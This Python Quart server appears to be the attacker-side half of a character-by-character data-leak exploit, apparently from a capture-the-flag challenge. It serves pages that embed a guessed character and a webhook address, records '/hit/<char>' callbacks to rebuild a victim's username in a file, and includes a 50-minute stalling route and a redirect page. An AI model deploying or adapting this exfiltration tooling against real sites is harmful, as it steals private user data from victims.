from quart import Quart, Response, request, render_template
import os
import asyncio
import random
from redirector.state import state

app = Quart(__name__)
BASE_DIR = os.path.abspath(".")

@app.route("/verify/<token>")
async def verify(token):
    print("[Quart] /verify requested — sleeping for 50 min")
    await asyncio.sleep(50 * 60)
    return Response("Verification complete after 50 min/try.\n", mimetype="text/plain")

@app.route("/redirect")
async def redirectTo():
    redirectTo = request.args.get("redirectTo")
    return await render_template("redirect.html", redirectTo=redirectTo)

@app.route("/hit/<char>")
async def hit(char):
    if char in state["all_char_arr"]:
        print(f"❌ {state['pos']} Remove from allchararr {char}")
        state["all_char_arr"].remove(char)
    state["list_char"].append(char)
    return Response("ok", mimetype="text/plain")

@app.route("/viewhit")
async def viewhit():
    return Response("".join(state["list_char"]), mimetype="text/plain")

@app.route("/")
async def index():
    try:
        trying = random.choice(state["all_char_arr"])
        print(f"Trying character: {trying}")
        state["process"][trying] += 1
        webhook = state["webhook"]
        state["char_try_now"] = trying
        print(f'state process: {state["process"]}, currently trying {trying}')
        print(f'slot char hit: {state["list_char"]}')
        print(f'slot char to-try: {state["all_char_arr"]}')
        if state["process"][trying] >= 2:
            state["founded"][state["pos"]] = trying
            print(f"✅ {state['pos']} Confident in: {trying}")
            with open('username_reconstructed.txt', 'a') as f:
                f.write(trying)
                
        webhookdomport = webhook.split('://')[1]
        return await render_template("index.html", webhook=webhook,available_char=trying, identifier=state["pos"], webhookwithoutport=webhookdomport.split(':')[0], webhookport=webhookdomport.split(':')[1])
    except Exception as e:
        return Response(f"Error: {e}", mimetype="text/plain")